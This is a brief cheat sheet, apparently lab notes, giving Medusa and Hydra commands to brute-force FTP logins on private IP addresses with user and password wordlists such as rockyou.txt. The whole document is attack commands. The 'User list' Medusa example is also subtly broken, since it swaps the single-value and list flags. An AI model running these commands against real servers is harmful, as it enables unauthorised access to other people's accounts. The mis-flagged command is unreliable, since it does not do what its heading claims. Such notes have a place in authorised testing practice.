---

---
# Medusa
Pass list:
```shell-session
medusa -u fiona -P /pass/list -h 10.129.203.7 -M ftp 
```
User list:
```shell-session
medusa -u /user/list -P password1! -h 10.129.203.7 -M ftp 
```
User list and pass list:
```shell-session
medusa -U /user/list -P /pass/list -h 10.129.203.7 -M ftp 
```

# Hydra
```
hydra -l user1 -P /usr/share/wordlists/rockyou.txt ftp://192.168.2.142
```
 